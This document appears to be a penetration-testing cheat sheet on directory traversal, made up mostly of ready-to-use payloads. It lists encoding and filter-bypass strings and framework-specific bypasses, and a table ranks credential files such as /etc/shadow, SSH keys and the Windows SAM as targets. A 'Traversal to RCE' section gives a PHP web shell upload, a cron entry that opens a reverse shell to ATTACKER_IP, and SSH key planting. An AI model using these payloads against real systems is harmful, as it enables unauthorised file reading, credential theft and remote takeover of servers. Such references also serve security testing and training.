# Directory Traversal

> Directory Traversal (also known as Path Traversal or dot-dot-slash attack) is a vulnerability that allows an attacker to read, and sometimes write, arbitrary files on the server by manipulating file path references. By using special character sequences like `../`, attackers can escape the intended directory and access files and directories stored outside the web root or application's designated folder. Unlike File Inclusion, directory traversal does not execute the target file — it reads its contents.

## Summary

* [Tools](#tools)
* [Basic Traversal Sequences](#basic-traversal-sequences)
* [Encoding Bypass](#encoding-bypass)
    * [URL Encoding](#url-encoding)
    * [Double Encoding](#double-encoding)
    * [Unicode / UTF-8 Encoding](#unicode--utf-8-encoding)
    * [Overlong UTF-8](#overlong-utf-8)
    * [Backslash Variations](#backslash-variations)
* [Null Byte Injection](#null-byte-injection)
* [Filter Bypass Techniques](#filter-bypass-techniques)
    * [Dot-Dot Stripped](#dot-dot-stripped)
    * [Slash Stripped](#slash-stripped)
    * [Path Keyword Blocked](#path-keyword-blocked)
    * [Absolute Path Restriction](#absolute-path-restriction)
* [OS-Specific Target Files](#os-specific-target-files)
    * [Linux Interesting Files](#linux-interesting-files)
    * [Windows Interesting Files](#windows-interesting-files)
* [Traversal in Different Contexts](#traversal-in-different-contexts)
    * [File Parameter](#file-parameter)
    * [Cookie Values](#cookie-values)
    * [HTTP Headers](#http-headers)
    * [File Upload Filename](#file-upload-filename)
    * [JSON / XML Parameters](#json--xml-parameters)
    * [POST Body Parameters](#post-body-parameters)
* [Framework-Specific Bypasses](#framework-specific-bypasses)
    * [Tomcat ..;/ Bypass](#tomcat--bypass)
    * [Spring Path Normalization](#spring-path-normalization)
    * [IIS Short Filename Disclosure](#iis-short-filename-disclosure)
    * [Nginx Alias Misconfiguration](#nginx-alias-misconfiguration)
    * [Express.js / Node.js](#expressjs--nodejs)
* [Traversal to RCE](#traversal-to-rce)
* [Automated Tools](#automated-tools)
* [Labs](#labs)
* [References](#references)


## Tools

* [wireghoul/dotdotpwn](https://github.com/wireghoul/dotdotpwn) - Directory traversal fuzzer
* [maurosoria/dirsearch](https://github.com/maurosoria/dirsearch) - Web path scanner
* [ffuf](https://github.com/ffuf/ffuf) - Fast web fuzzer for path testing
* [Burp Suite](https://portswigger.net/burp) - Intruder/scanner with traversal detection
* [wfuzz](https://github.com/xmendez/wfuzz) - Web application fuzzer


## Basic Traversal Sequences

The core concept is using `../` (or `..\` on Windows) to navigate up the directory tree:

```
../
..\
../../../etc/passwd
..\..\..\windows\win.ini
```

**Increasing depth (when the exact depth from web root is unknown):**

```
./etc/passwd
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
```

**Forward slash vs backslash:**

```
../../../etc/passwd         (Unix)
..\..\..\windows\win.ini   (Windows)
..\/..\/..\/etc/passwd      (mixed - some parsers normalize)
../../../windows/win.ini    (Windows also accepts forward slashes)
```


## Encoding Bypass

### URL Encoding

Replace characters with their URL-encoded equivalents:

```
%2e%2e%2f                       →  ../
%2e%2e/                         →  ../
..%2f                           →  ../
%2e%2e%5c                       →  ..\
..%5c                           →  ..\

# Full payloads
..%2f..%2f..%2fetc%2fpasswd
..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%2f..%2f..%2fwindows%2fwin.ini
```

### Double Encoding

When the application or WAF decodes once but then decodes again at a different layer:

```
%252e%252e%252f                 →  %2e%2e%2f  →  ../
..%252f                         →  ..%2f       →  ../
%252e%252e%255c                 →  %2e%2e%5c  →  ..\

# Full payloads
..%252f..%252f..%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%252f..%252f..%252fwindows%252fwin.ini
```

**Triple encoding (rare but possible):**

```
%25252e%25252e%25252f           →  %252e%252e%252f  →  %2e%2e%2f  →  ../
```

### Unicode / UTF-8 Encoding

Some applications perform Unicode normalization that converts special characters:

```
..%c0%af..%c0%af..%c0%afetc/passwd      (overlong encoding of /)
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd  (fullwidth solidus ／)
..%c1%9c..%c1%9c..%c1%9cetc/passwd      (overlong encoding of \)
..%u2215..%u2215..%u2215etc/passwd       (IIS Unicode division slash)
..%u2216..%u2216..%u2216etc/passwd       (IIS Unicode set minus)
```

### Overlong UTF-8

Overlong UTF-8 sequences represent ASCII characters in multi-byte form:

```
# '/' (0x2F) overlong encodings:
%c0%af           (2-byte overlong)
%e0%80%af        (3-byte overlong)
%f0%80%80%af     (4-byte overlong)

# '.' (0x2E) overlong encodings:
%c0%ae           (2-byte overlong)
%e0%80%ae        (3-byte overlong)

# '\' (0x5C) overlong encodings:
%c1%9c           (2-byte overlong)
%e0%81%9c        (3-byte overlong)

# Full payload
%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd
```

### Backslash Variations

Windows accepts both `/` and `\`. Some filters only block one:

```
..\..\..\..\windows\win.ini
..%5c..%5c..%5c..%5cwindows%5cwin.ini
..%255c..%255c..%255c..%255cwindows%255cwin.ini
```


## Null Byte Injection

Terminate the string early to strip appended extensions (PHP < 5.3.4, older Java):

```
../../../etc/passwd%00
../../../etc/passwd%00.jpg
../../../etc/passwd%00.php
../../../etc/passwd%2500
../../../etc/passwd%25%30%30
```


## Filter Bypass Techniques

### Dot-Dot Stripped

If the application strips `../`, layer or nest traversal sequences:

```
....//....//....//etc/passwd
....\/....\/....\/etc/passwd
..../\..../\..../\etc/passwd
....\\....\\....\\etc/passwd
......///......///......///etc/passwd

# Double traversal (stripped once, traversal remains)
....//etc/passwd             →  ../etc/passwd (after strip)
....//..////....//etc/passwd
```

### Slash Stripped

If `/` is stripped:

```
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
```

### Path Keyword Blocked

If specific keywords like `etc` or `passwd` are blocked:

```
# Wildcard bypass (bash globbing won't work in traversal, but encoding does)
/etc/p%61sswd
/e%74c/passwd
/etc/pass%77d
/%65%74%63/%70%61%73%73%77%64

# Case variation (some file systems are case-insensitive)
/ETC/PASSWD               (won't work on Linux, works on case-insensitive FS)
/Windows/Win.ini           (Windows is case-insensitive)
```

### Absolute Path Restriction

When the application requires the path to start with a specific directory:

```
# Traverse from allowed path
/var/www/html/../../../etc/passwd
/images/../../../etc/passwd

# Using path normalization
/var/www/html/....//....//....//etc/passwd
```


## OS-Specific Target Files

### Linux Interesting Files

| Priority | File | Purpose |
|----------|------|---------|
| **High** | `/etc/passwd` | User enumeration (always readable) |
| **High** | `/etc/shadow` | Password hashes (root only) |
| **High** | `/root/.ssh/id_rsa` | Root SSH private key |
| **High** | `/home/<user>/.ssh/id_rsa` | User SSH private keys |
| **High** | `/proc/self/environ` | Environment variables (may contain secrets) |
| **High** | `/etc/ssh/sshd_config` | SSH configuration |
| Medium | `/etc/hostname` | Server hostname |
| Medium | `/etc/hosts` | Host mappings |
| Medium | `/etc/crontab` | Scheduled tasks |
| Medium | `/etc/resolv.conf` | DNS configuration |
| Medium | `/etc/issue` | OS identification |
| Medium | `/etc/os-release` | OS version |
| Medium | `/root/.bash_history` | Root command history |
| Medium | `/home/<user>/.bash_history` | User command history |
| Medium | `/proc/version` | Kernel version |
| Medium | `/proc/self/cmdline` | Running process command |
| Medium | `/proc/self/fd/<n>` | Open file descriptors |
| Medium | `/proc/net/tcp` | Active TCP connections |
| Medium | `/proc/sched_debug` | Scheduler debug info |
| Low | `/etc/apache2/apache2.conf` | Apache configuration |
| Low | `/etc/nginx/nginx.conf` | Nginx configuration |
| Low | `/etc/mysql/my.cnf` | MySQL configuration |
| Low | `/etc/redis/redis.conf` | Redis configuration (may have password) |
| Low | `/var/log/apache2/access.log` | Apache access log |
| Low | `/var/log/auth.log` | Authentication log |

### Windows Interesting Files

| Priority | File | Purpose |
|----------|------|---------|
| **High** | `C:\Windows\win.ini` | Proof of traversal (always readable) |
| **High** | `C:\Windows\System32\config\SAM` | Password hashes |
| **High** | `C:\Windows\System32\config\SYSTEM` | System hive |
| **High** | `C:\inetpub\wwwroot\web.config` | IIS config (connection strings, keys) |
| **High** | `C:\Windows\Panther\Unattend.xml` | May contain plaintext credentials |
| Medium | `C:\Windows\system.ini` | System initialization |
| Medium | `C:\Windows\System32\drivers\etc\hosts` | Hosts file |
| Medium | `C:\Windows\debug\NetSetup.log` | Domain join info |
| Medium | `C:\Windows\repair\SAM` | Backup SAM file |
| Medium | `C:\Windows\System32\config\RegBack\SAM` | Registry backup SAM |
| Medium | `C:\inetpub\logs\LogFiles\` | IIS logs |
| Low | `C:\ProgramData\MySQL\MySQL Server *\my.ini` | MySQL config |
| Low | `C:\xampp\apache\conf\httpd.conf` | XAMPP Apache config |
| Low | `C:\xampp\mysql\data\mysql\user.MYD` | XAMPP MySQL users |
| Low | `C:\Users\<user>\.ssh\id_rsa` | User SSH key |


## Traversal in Different Contexts

### File Parameter

The most obvious location — a URL parameter referencing a file:

```
http://target.com/download?file=../../../etc/passwd
http://target.com/view?doc=../../../etc/passwd
http://target.com/static?path=../../../etc/passwd
http://target.com/image?name=../../../etc/passwd
http://target.com/page?template=../../../etc/passwd
http://target.com/load?module=../../../etc/passwd
http://target.com/read?f=../../../etc/passwd
```

### Cookie Values

Some applications read file paths from cookies:

```
Cookie: template=../../../etc/passwd
Cookie: lang=../../../etc/passwd
Cookie: theme=../../../etc/passwd%00
Cookie: skin=....//....//....//etc/passwd
```

### HTTP Headers

Path traversal in various HTTP headers the server processes:

```
Referer: ../../../etc/passwd
X-Forwarded-Host: ../../../etc/passwd
X-Original-URL: /static/../../../etc/passwd
X-Rewrite-URL: /static/../../../etc/passwd
Content-Disposition: form-data; name="file"; filename="../../../tmp/shell.php"
```

### File Upload Filename

The filename in a multipart upload can contain traversal sequences:

```http
Content-Disposition: form-data; name="file"; filename="../../../var/www/html/shell.php"
Content-Type: application/octet-stream

<?php system($_GET['cmd']); ?>
```

```http
Content-Disposition: form-data; name="file"; filename="..%2f..%2f..%2fvar%2fwww%2fhtml%2fshell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
```

### JSON / XML Parameters

```json
{"file": "../../../etc/passwd"}
{"template": "../../../etc/passwd"}
{"path": "....//....//....//etc/passwd"}
```

```xml
<request>
  <filename>../../../etc/passwd</filename>
</request>
```

### POST Body Parameters

```
file=../../../etc/passwd&action=download
template=....//....//....//etc/passwd
path=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```


## Framework-Specific Bypasses

### Tomcat ..;/ Bypass

Tomcat treats the `;` as a path parameter separator and strips everything between `;` and the next `/`, while Nginx or other reverse proxies do not:

```
/api/v1/public/..;/admin/users
/api/v1/public/..;/manager/html
/api/v1/v/..;/admin/secret

# Nginx sees: /api/v1/public/..;/admin/users (matches /api/v1/public/ — allowed)
# Tomcat resolves: /api/v1/admin/users (traversal!)
```

**Variations:**

```
/..;/
/..;x/
/..;abcdef/
/..;/..;/
..;/..;/..;/
```

**Combined with WebDAV:**

```
/..;/..;/WEB-INF/web.xml
/..;/..;/META-INF/context.xml
```

### Spring Path Normalization

Spring normalizes paths after security filters have already matched:

```
# Spring Boot Actuator bypass
/actuator/../api/v1/secret
/actuator/health/../../api/v1/secret
/actuator/health/../../../target

# Spring Security filter bypass
/ADMIN                    (case-insensitive matching)
//admin                   (double slash)
/admin/                   (trailing slash)
/./admin                  (dot segment)
/admin;foo=bar            (matrix variables)
/admin%0a                 (newline)
```

### IIS Short Filename Disclosure

IIS supports 8.3 short filenames. Use `~` to discover file/directory names:

```
# Probe for existence of files starting with specific characters
http://target.com/~1               → 404 = no files
http://target.com/a~1              → 404 = no files starting with 'a'
http://target.com/s~1              → different response = file starting with 's' exists!
http://target.com/se~1             → narrows to 'se...'
http://target.com/sec~1.           → discovers extension

# Example short names
BACKUP~1.SQL    →  backup_database.sql
CONFIG~1.BAK    →  configuration.bak
WEB~1.CON       →  web.config
```

**Tool:** [irsdl/IIS-ShortName-Scanner](https://github.com/irsdl/IIS-ShortName-Scanner)

```bash
java -jar iis_shortname_scanner.jar http://target.com/
```

### Nginx Alias Misconfiguration

When `alias` is used without a trailing slash, path traversal is possible:

```nginx
# Vulnerable configuration (no trailing slash on location)
location /files {
    alias /var/www/files/;
}
```

```
# Traverse outside the alias directory
http://target.com/files../etc/passwd
http://target.com/files..%2fetc%2fpasswd
```

The fix is to match trailing slashes: `location /files/` with `alias /var/www/files/;`.

### Express.js / Node.js

```
# dot-dot in URL-encoded form
http://target.com/static/%2e%2e/%2e%2e/%2e%2e/etc/passwd

# Backslash on Windows Node.js
http://target.com/static/..%5c..%5c..%5cwindows%5cwin.ini

# Using path.join without sanitization
http://target.com/download?file=../../etc/passwd
```


## Traversal to RCE

Path traversal alone reads files. Combine it with other techniques for code execution:

**Write to web root (if write traversal exists):**

```
PUT /save?path=../../../var/www/html/shell.php HTTP/1.1
Content-Type: text/plain

<?php system($_GET['cmd']); ?>
```

**Write to cron:**

```
PUT /save?path=../../../etc/cron.d/reverse HTTP/1.1
Content-Type: text/plain

* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

**Write SSH authorized_keys:**

```
PUT /save?path=../../../root/.ssh/authorized_keys HTTP/1.1

ssh-rsa AAAA...attacker_key attacker@evil
```

**Read sensitive credentials → pivot:**

1. Read `/etc/shadow` → crack hashes
2. Read SSH keys → SSH as that user
3. Read application config → database credentials
4. Read `.env` files → API keys, secrets
5. Read `web.config` → connection strings

**Combine with log poisoning (see File Inclusion):**

1. Read `/var/log/apache2/access.log` to confirm it's accessible
2. Inject PHP code via User-Agent header
3. If a File Inclusion vulnerability also exists, include the poisoned log


## Automated Tools

**dotdotpwn:**

```bash
# HTTP module
dotdotpwn -m http -h target.com -f /etc/passwd -k "root:" -d 8

# HTTP with URL
dotdotpwn -m http-url -u "http://target.com/download?file=TRAVERSAL" -k "root:"

# FTP module
dotdotpwn -m ftp -h target.com -f /etc/passwd
```

**ffuf:**

```bash
# Fuzz file parameter with traversal wordlist
ffuf -u "http://target.com/download?file=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc 200 -fs 0

# Fuzz with encoding variations
ffuf -u "http://target.com/download?file=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-LFISuite-pathtotest-huge.txt \
  -mc 200 -fs 0
```

**Burp Suite Intruder:**

```
# Use these wordlists in Intruder
Payloads: Fuzzing - path traversal (single file)
Payloads: Fuzzing - path traversal (file and directory)
```

**Manual curl testing script:**

```bash
#!/bin/bash
TARGET="http://target.com/download?file="
DEPTHS=(1 2 3 4 5 6 7 8)
FILE="/etc/passwd"

for d in "${DEPTHS[@]}"; do
    TRAVERSE=$(printf '../%.0s' $(seq 1 $d))
    echo "[*] Testing depth $d: ${TRAVERSE}${FILE}"
    CODE=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${TRAVERSE}${FILE}")
    SIZE=$(curl -s "${TARGET}${TRAVERSE}${FILE}" | wc -c)
    echo "    Status: $CODE, Size: $SIZE"
done
```

**wfuzz:**

```bash
wfuzz -c -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  --hc 404 --hh 0 \
  "http://target.com/download?file=FUZZ"
```


## Labs

* [PortSwigger - File Path Traversal](https://portswigger.net/web-security/file-path-traversal)
* [HackTheBox](https://www.hackthebox.com) - Multiple machines with path traversal
* [TryHackMe - Path Traversal](https://tryhackme.com)
* [OWASP WebGoat](https://owasp.org/www-project-webgoat/)
* [PentesterLab - Path Traversal exercises](https://pentesterlab.com)


## References

* [OWASP - Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
* [PayloadsAllTheThings - Directory Traversal](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal)
* [HackTricks - Path Traversal](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
* [PortSwigger - Directory Traversal](https://portswigger.net/web-security/file-path-traversal)
* [IIS ShortName Scanner](https://github.com/irsdl/IIS-ShortName-Scanner)
* [dotdotpwn](https://github.com/wireghoul/dotdotpwn)
* [Seclists Path Traversal Wordlists](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI)
* [Orange Tsai - Breaking Parser Logic](https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf)
